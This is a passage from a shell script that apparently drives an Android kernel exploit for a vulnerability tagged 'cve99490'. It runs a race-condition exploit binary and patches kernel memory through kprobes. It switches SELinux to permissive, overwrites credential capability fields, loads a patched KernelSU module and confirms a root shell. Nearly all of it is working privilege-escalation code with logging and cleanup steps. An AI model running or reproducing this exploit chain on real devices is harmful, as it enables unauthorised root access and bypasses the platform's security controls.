                  P3_TMAX_PIPE P3_TMAX_PIPE_FILE P3_TMAX_PIPE_OFF P3_TMAX_PIPE_DATA \
                  P3_EBITMAP P3_EBITMAP_RESTORE P3_WTARGET
            WACOM_99490_RACE=1 WORKTOUCH_RACE=1 P3_EBITMAP=1 \
              P3_EBITMAP_RESTORE=$RESTORE P3_WTARGET=$TGT \
              P3_EBITMAP_HOLD_MS=30000 \
              "$BIN" worktouch_race 1024 > "$D/cve99490-engine-ebm.log" 2>&1 &
            EB_EPID=$!
            i=0
            while [ $i -lt 300 ]; do
              i=$((i+1))
              grep -q 'EBITMAP_INSTALLED' "$D/cve99490-engine-ebm.log" 2>/dev/null && { EBM_INS=1; break; }
              kill -0 "$EB_EPID" 2>/dev/null || break
              sleep 0.1
            done
            echo "HB99490_EBITMAP=installed $EBM_INS"
            if [ "$EBM_INS" = "1" ]; then
              # 引擎装完假链会自己 setprop 触发 init 加载；触发完成后立刻
              # 移走 hb.go，避免 10 秒 KSU 等待窗口里其它 GetProperty 再次
              # fork 出多余的 init_module。
              i=0
              while [ $i -lt 50 ]; do
                i=$((i+1))
                grep -q 'EBITMAP_TRIGGERED' "$D/cve99490-engine-ebm.log" 2>/dev/null && break
                kill -0 "$EB_EPID" 2>/dev/null || break
                sleep 0.1
              done
              rm -f /sdcard/cccodroid/hb.go
              i=0
              while [ $i -lt 200 ]; do
                i=$((i+1))
                [ -f /sdcard/cccodroid/hb.rc ] && break
                [ -f /sdcard/cccodroid/hb.loaded ] && break
                kill -0 "$EB_EPID" 2>/dev/null || break
                sleep 0.1
              done
              # hb.rc 是 4 字节小端 u32（rc 原值），按字节转十六进制比较；
              # 0=00000000，EEXIST=-17=efffffff，EACCES=-13=f3ffffff。
              EBITMAP_LOAD_RC=$(od -An -tx1 /sdcard/cccodroid/hb.rc 2>/dev/null | tr -d ' \n')
              [ -z "$EBITMAP_LOAD_RC" ] && EBITMAP_LOAD_RC=none
              if [ -f /sdcard/cccodroid/hb.loaded ] || grep -Eq '^(kernelsu|kernelsu_lkm) ' /proc/modules 2>/dev/null; then
                MODULE=loaded
              elif [ "$EBITMAP_LOAD_RC" = "00000000" ]; then
                MODULE=loaded
              elif [ "$EBITMAP_LOAD_RC" = "efffffff" ]; then
                MODULE=eexist; WARM=1
              elif [ "$EBITMAP_LOAD_RC" = "f3ffffff" ]; then
                MODULE=denied
              fi
              echo "HB99490_EBITMAP=load rc=$EBITMAP_LOAD_RC module=$MODULE"
              i=0
              while [ $i -lt 300 ]; do
                i=$((i+1))
                grep -q 'EBITMAP_RESTORE' "$D/cve99490-engine-ebm.log" 2>/dev/null && { EBM_RS=1; break; }
                kill -0 "$EB_EPID" 2>/dev/null || break
                sleep 0.1
              done
              if [ "$EBM_RS" = "1" ]; then
                # The engine has fired its single trigger and restored the
                # map; drop the fork gate before the verification wobbles so
                # no further GetProperty call can run init_module again.
                rm -f /sdcard/cccodroid/hb.go
                while :; do
                  HEAD1=$(eb_rd64 "$TGT"); HIGH1=$(eb_rd64 "$(eb_add "$TGT" 0x8)")
                  if [ "$(eb_norm "$HEAD1")" = "$(eb_norm "$HEAD0")" ] &&
                     [ "$(eb_norm "$HIGH1")" = "$(eb_norm "$HIGH0")" ]; then
                    : > /data/local/tmp/hb.mapok
                    EBM_VERIFIED=1
                    break
                  fi
                  EBM_RETRY=$((EBM_RETRY+1))
                  if [ "$EBM_RETRY" -ge 2 ]; then
                    echo "HB99490_EBITMAP=restore_mismatch head=$HEAD1 high=$HIGH1"
                    break
                  fi
                  : > /data/local/tmp/hb.mapretry
                  sleep 0.5
                done
                echo "HB99490_EBITMAP=restore verified=$EBM_VERIFIED tries=$EBM_RETRY"
              else
                echo "HB99490_EBITMAP=restore missing"
              fi
              i=0
              while [ $i -lt 200 ]; do
                i=$((i+1))
                kill -0 "$EB_EPID" 2>/dev/null || break
                sleep 0.1
              done
              kill "$EB_EPID" 2>/dev/null
              wait "$EB_EPID" 2>/dev/null
              ERC_EBM=$?
              grep -q 'EBITMAP_VERIFIED' "$D/cve99490-engine-ebm.log" 2>/dev/null && EBM_VERIFIED=1
              echo "HB99490_EBITMAP_ENGINE_RC=$ERC_EBM"
            else
              wait "$EB_EPID" 2>/dev/null
              ERC_EBM=$?
              echo "HB99490_EBITMAP_ENGINE_RC=$ERC_EBM"
            fi
          else
            echo "HB99490_EBITMAP=fail(map_not_clean head=$HEAD0 high=$HIGH0)"
          fi
        fi
      else
        echo "HB99490_EBITMAP=fail(hook_write)"
      fi
    else
      echo "HB99490_EBITMAP=fail(cave_write)"
    fi
  else
    echo "HB99490_EBITMAP=fail(ko_stage)"
  fi
  # Self-cleanup on both paths: the hook's own kprobe events (an empty
  # hb.cmd makes the payload delete them), tracing, the two libbase page
  # patches, markers and the staged KO.
  rm -f /sdcard/cccodroid/hb.go
  # 99490 payload 不响应空命令自删（空行对 dyn_events 是 no-op）；逐个
  # 删除本路线创建的探针，否则 kprobe_events 会累积旧地址的事件。
  if [ -s "$EB_DEL" ]; then
    cat "$EB_DEL" > /sdcard/cccodroid/hb.cmd 2>/dev/null
    setprop security.perf_harden 1
    sleep 0.05
    setprop security.perf_harden 0
    sleep 0.20
    rm -f /sdcard/cccodroid/hb.cmd
  fi
  rm -f "$EB_DEL"
  echo "HB99490_EBITMAP_KPROBE_LEFT=$(wc -c < /sys/kernel/tracing/kprobe_events 2>/dev/null)"
  echo 0 > /sys/kernel/tracing/tracing_on 2>/dev/null
  il_cleanup_events
  il_restore
  rm -f /sdcard/cccodroid/hb.ko /sdcard/cccodroid/hb.go /sdcard/cccodroid/hb.loaded /sdcard/cccodroid/hb.rc /sdcard/cccodroid/hb.cmd
  rm -f /data/local/tmp/hb.mapok /data/local/tmp/hb.mapretry
  echo "HB99490_ENGINE_RC=$ERC_EBM"
  echo "HB99490_MODULE=$MODULE"
  echo "HB99490_CRED=skip(ebitmap)"
  phase engine_ebm
  case "$MODULE" in loaded|eexist) EBM_LOAD_OK=1;; *) EBM_LOAD_OK=0;; esac
  if [ "$EBM_INS" = "1" ] && [ "$EBM_LOAD_OK" = "1" ] && [ "$EBM_VERIFIED" = "1" ] &&
     [ "$(cat /sys/fs/selinux/enforce 2>/dev/null)" = "1" ]; then
    EBM_OK=1
  fi
  if [ "$EBM_OK" = "1" ]; then
    echo "HB99490_EBITMAP=ok"
  else
    echo "HB99490_EBITMAP=fail"
    if [ "$EBM_INS" = "1" ] && [ "$EBM_VERIFIED" != "1" ]; then
      # The fake chain may still be linked: the only safe action is a reboot.
      echo "HB99490_REBOOT_REQUIRED=1"
    fi
    echo "HB99490_DONE=0 rc=ebitmap_failed enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
    exit 1
  fi
fi
# 3b) C + load shot: only after E made the state permissive.  One P3 race
#     writes the private cred's cap_permitted/effective, then the engine
#     calls finit_module(allow_shell=1) on the patched manager LKO.
CRED_OK=0
if [ "${CRED_SKIP:-0}" != "1" ]; then
MODULE=fail
if [ "$SEL_OK" -eq 1 ]; then
  unset P3_SELINUX
  export P3_CREDLEAK=1
  export P3_WOFF=0x38
  export P3_WCOUNT=4
  export P3_WSIZE=32
  export P3_WRSIZE=0
  export P3_WDATA=ffffffff1f000000ffffffff1f000000
  export P3_LOAD="$KO_OUT"
  C_TRY=0
  while [ "$C_TRY" -lt "$ATTEMPTS" ]; do
    C_TRY=$((C_TRY+1))
    MODULE=fail
    CRED_OK=0
    "$BIN" p3 24 > "$D/cve99490-engine-c.log" 2>&1
    ERC_C=$?
    tail -20 "$D/cve99490-engine-c.log"
    if grep -q 'P3LOAD finit_module rc=0' "$D/cve99490-engine-c.log" 2>/dev/null; then
      MODULE=loaded
    elif grep -q 'errno=17' "$D/cve99490-engine-c.log" 2>/dev/null; then
      MODULE=eexist
    fi
    CAP=$(sed -n 's/^AFTER CapEff:[[:space:]]*//p' "$D/cve99490-engine-c.log" 2>/dev/null | tail -1)
    if [ -n "$CAP" ] && [ "$CAP" != "0000000000000000" ]; then
      CRED_OK=1
    fi
    if [ "$MODULE" != "fail" ] && [ "$CRED_OK" -eq 1 ]; then
      break
    fi
    echo "HB99490_C_ATTEMPT=$C_TRY fail"
    sleep 0.05
  done
  echo "HB99490_C_TRIES=$C_TRY"
else
  ERC_C=skip
fi
echo "HB99490_ENGINE_RC=$ERC_C"
echo "HB99490_MODULE=$MODULE"
if [ "$CRED_OK" -eq 1 ]; then
  echo "HB99490_CRED=ok"
else
  echo "HB99490_CRED=fail"
fi
fi
phase engine_c
fi

# 4) Safety net: a run killed after the E write must not leave the device
#    permissive.  The engine/KSU restore enforcing on the success path; this
#    only fires if that was skipped.
ENF=$(cat /sys/fs/selinux/enforce 2>/dev/null)
if [ "$ENF" != "1" ]; then
  for SU in /system/bin/su /data/adb/ksu/bin/su; do
    [ -x "$SU" ] || continue
    "$SU" -c 'printf 1 > /sys/fs/selinux/enforce' >/dev/null 2>&1 && break
  done
  echo "HB99490_ENFORCE_SAFETY=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
fi

# 5) Userspace stage through the su that allow_shell=1 provides.
if [ "$WARM" != "1" ]; then
  [ -f "$D/cve99490-engine-c.log" ] && [ "$(grep -c 'errno=17' "$D/cve99490-engine-c.log" 2>/dev/null)" != "0" ] && WARM=1
fi
{
  echo "ALLOW_SHELL=1"
  echo "SELINUX_HIDE=$SELINUX_HIDE"
  echo "SU_COMPAT=$SU_COMPAT"
  echo "KERNEL_UMOUNT=$KERNEL_UMOUNT"
  echo "ADB_ROOT=$ADB_ROOT"
  echo "MANAGER_PKG=$MANAGER_PKG"
  echo "KSUD_SRC=$KSUD"
  echo "KSU_LIB_DIR=$KSU_LIB_DIR"
  echo "WARM=$WARM"
  echo "LOG=$POSTLOG"
  echo "DONE=$DONE"
} > "$OPTS"
SU_BIN=""
for SU in /system/bin/su /data/adb/ksu/bin/su; do
  [ -x "$SU" ] || continue
  if "$SU" -c 'true' >/dev/null 2>&1; then
    SU_BIN="$SU"
    break
  fi
done
if [ -n "$SU_BIN" ]; then
  /system/bin/timeout 180 "$SU_BIN" -c "sh '$POST'"
  echo "HB99490_POST_RC=$?"
  tail -30 "$POSTLOG" 2>/dev/null
else
  echo "HB99490_POST_RC=no_su"
fi
phase post

# 6) Done marker (the post writes it from its EXIT trap).
if [ -f "$DONE" ]; then
  cat "$DONE"
else
  echo "HB99490_DONE=0 rc=post_missing enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
fi

# 7) su reachability from the shell (allow_shell=1 is the engine's param),
#    plus the final enforcing state the App checks.
if [ -n "$SU_BIN" ]; then
  SUD=$(/system/bin/timeout 20 "$SU_BIN" -c id 2>&1)
  case "$SUD" in
    *"uid=0"*) echo "HB99490_SU=ok" ;;
    *) echo "HB99490_SU=fail" ;;
  esac
else
  echo "HB99490_SU=fail"
fi
echo "HB99490_ENFORCE=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
if [ "$(cat /sys/fs/selinux/enforce 2>/dev/null)" != "1" ]; then
  # E succeeded but load/post failed and no su could restore enforcing:
  # the only safe action is a reboot (the caller shows this verbatim).
  echo "HB99490_REBOOT_REQUIRED=1"
fi
phase total
